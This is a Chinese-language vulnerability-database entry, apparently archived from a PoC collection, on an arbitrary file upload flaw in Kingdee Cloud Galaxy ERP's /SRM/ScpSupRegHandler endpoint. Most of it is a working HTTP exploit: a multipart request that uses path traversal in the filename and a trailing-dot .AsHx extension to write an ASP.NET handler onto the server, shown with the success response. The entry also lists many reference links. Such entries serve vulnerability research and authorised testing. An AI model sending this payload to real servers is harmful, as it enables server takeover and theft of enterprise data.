---
title: 金蝶云星空 /ScpSupRegHandler 路径存在任意文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: 金蝶
product: 金蝶云星空
published: '2023-11-01'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/eff4c35e-ee6c-4ef3-aa17-0debe079b983
biupoc_url: https://poc.biu.life/ti/YhW7TMivv9ECvgpWWN5lMxkwHxrTPsCFW1HpowG3fmq9KnB8eT69T9fjUmoAtZ4HECwq_SYkZmxRxY_C3E34kwDMHxmY182ybVwAFK84Wd4UNnW0kM3lcdFP58Jc6r8Srw
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E8%9D%B6/%E9%87%91%E8%9D%B6OA%E4%BA%91%E6%98%9F%E7%A9%BA%20ScpSupRegHandler%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.h3c.com/cn/d_202312/1978826_30003_0.htm
- https://blog.csdn.net/weixin_43981050/article/details/134523305
- https://stack.chaitin.com/vuldb/detail/eff4c35e-ee6c-4ef3-aa17-0debe079b983
- http://nic.cqrk.edu.cn/2023_11/20_10/content-42387.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E9%87%91%E8%9D%B6OA-%E4%BA%91%E6%98%9F%E7%A9%BA-ScpSupRegHandler-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.secrss.com/articles/60830
- https://cn-sec.com/archives/2224990.html
- https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E9%87%91%E8%9D%B6OA%20%E4%BA%91%E6%98%9F%E7%A9%BA%20ScpSupRegHandler%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/m0_73896875/article/details/134574435
- https://qkl.seebug.org/appdir/Kingdee
- https://peiqi.wgpsec.org/dynamic/
- https://gitea.com/Run0nceEx/POC
- http://wiki.tidesec.com/log
- https://cn-sec.com/archives/2227555.html
- https://cn-sec.com/archives/2230811.html
- https://stack.chaitin.com/tool/detail/1255
- https://stack.chaitin.com/poc/detail/4151
---

# 金蝶云星空 /ScpSupRegHandler 路径存在任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YhW7TMivv9ECvgpWWN5lMxkwHxrTPsCFW1HpowG3fmq9KnB8eT69T9fjUmoAtZ4HECwq_SYkZmxRxY_C3E34kwDMHxmY182ybVwAFK84Wd4UNnW0kM3lcdFP58Jc6r8Srw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：金蝶云星空
- **收录日期**：2023-11-01
- **PoC 状态**：Public

## 描述

金蝶云星空是一款云端企业资源管理（ERP）软件，为企业提供财务管理、供应链管理以及业务流程管理等一体化解决方案。2023年11月，互联网上披露金蝶云星空任意文件上传漏洞情报，攻击者可利用该漏洞上传任意文件，获取服务器控制权限。

## PoC

```http
POST /k3cloud/SRM/ScpSupRegHandler HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36
Accept-Encoding: gzip, deflate
Accept: */*
Connection: keep-alive
Content-Length: 872
Content-Type: multipart/form-data; boundary=40b740aec07d704d4b1bfcbd39e74a57

--40b740aec07d704d4b1bfcbd39e74a57
Content-Disposition: form-data; name="dbId_v"

.
--40b740aec07d704d4b1bfcbd39e74a57
Content-Disposition: form-data; name="FID"

2022
--40b740aec07d704d4b1bfcbd39e74a57
Content-Disposition: form-data; name="FAtt"; filename="../../../../uploadfiles/90c25edcf7876b866423957be777ee20.AsHx."
Content-Type: text/plain

<%@ WebHandler Language="C#" Class="TestHandler" %>
        using System;
        using System.Web;
        public class TestHandler : IHttpHandler {
            public void
            ProcessRequest (HttpContext context) {
                context.Response.ContentType= "text/plain";
                context.Response.Write("ea79db2085639bba76b3f64eeeccc7dc");
            }
            public bool IsReusable {
                get {return false; }
            }
        }
--40b740aec07d704d4b1bfcbd39e74a57--

HTTP/1.1 200 OK
Cache-Control: private
Content-Type: text/html; charset=utf-8
Server: Microsoft-IIS/8.5
X-AspNet-Version: 4.0.30319
X-Powered-By: ASP.NET
Date: Tue, 29 Jul 2025 03:19:13 GMT
Content-Length: 60

{
  "IsSuccess": true,
  "Msg": "附件保存成功！"
}
```

独立文件：[`pocs/2023/2023_金蝶云星空-scpsupreghandler-路径存在任意文件上传漏洞.http`](../../pocs/2023/2023_金蝶云星空-scpsupreghandler-路径存在任意文件上传漏洞.http)


## 参考链接

- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E8%9D%B6/%E9%87%91%E8%9D%B6OA%E4%BA%91%E6%98%9F%E7%A9%BA%20ScpSupRegHandler%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.h3c.com/cn/d_202312/1978826_30003_0.htm
- https://blog.csdn.net/weixin_43981050/article/details/134523305
- https://stack.chaitin.com/vuldb/detail/eff4c35e-ee6c-4ef3-aa17-0debe079b983
- http://nic.cqrk.edu.cn/2023_11/20_10/content-42387.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E9%87%91%E8%9D%B6OA-%E4%BA%91%E6%98%9F%E7%A9%BA-ScpSupRegHandler-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.secrss.com/articles/60830
- https://cn-sec.com/archives/2224990.html
- https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E9%87%91%E8%9D%B6OA%20%E4%BA%91%E6%98%9F%E7%A9%BA%20ScpSupRegHandler%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/m0_73896875/article/details/134574435
- https://qkl.seebug.org/appdir/Kingdee
- https://peiqi.wgpsec.org/dynamic/
- https://gitea.com/Run0nceEx/POC
- http://wiki.tidesec.com/log
- https://cn-sec.com/archives/2227555.html
- https://cn-sec.com/archives/2230811.html
- https://stack.chaitin.com/tool/detail/1255
- https://stack.chaitin.com/poc/detail/4151
